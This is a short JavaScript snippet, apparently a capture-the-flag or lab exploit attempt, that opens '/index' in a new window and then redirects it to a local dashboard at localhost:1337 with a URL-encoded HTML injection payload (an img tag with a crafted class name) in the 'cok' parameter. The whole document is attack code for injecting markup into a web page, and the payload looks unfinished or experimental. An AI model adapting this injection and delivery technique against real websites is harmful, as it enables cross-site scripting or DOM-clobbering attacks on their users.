

functionWindow = `requestAnimationFrame`
payload = `<img class='${functionWindow}'></img>`
const encodedPayload = encodeURIComponent(payload);
const w = window.open('/index');

const interval = setInterval(() => {
  try {
    if (w.document && w.document.readyState === 'complete') {
      w.location.href = `http://localhost:1337/dashboard?cok=payload${encodedPayload}`;
      clearInterval(interval);
    }
  } catch (e) {
    // May throw if window is cross-origin or closed
    console.error('Waiting for /index to load failed or window closed:', e);
    clearInterval(interval);
  }
}, 100);